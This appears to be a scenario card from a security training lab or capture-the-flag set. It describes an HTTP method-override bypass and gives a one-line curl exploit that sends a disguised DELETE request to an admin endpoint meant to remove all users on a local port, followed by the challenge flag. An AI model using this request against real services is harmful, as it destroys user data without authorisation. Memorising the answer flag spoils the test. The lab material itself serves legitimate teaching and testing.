# Scenario 136 — HTTP method override (X-HTTP-Method-Override) bypass

**Port:** 8136 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** API-VERB-OVR

`curl -X POST -H 'X-HTTP-Method-Override: DELETE' http://localhost:8136/admin/users/all`.

## Flag
`FLAG{b4fa87ec6275644d8e2c14f7866a148e}`
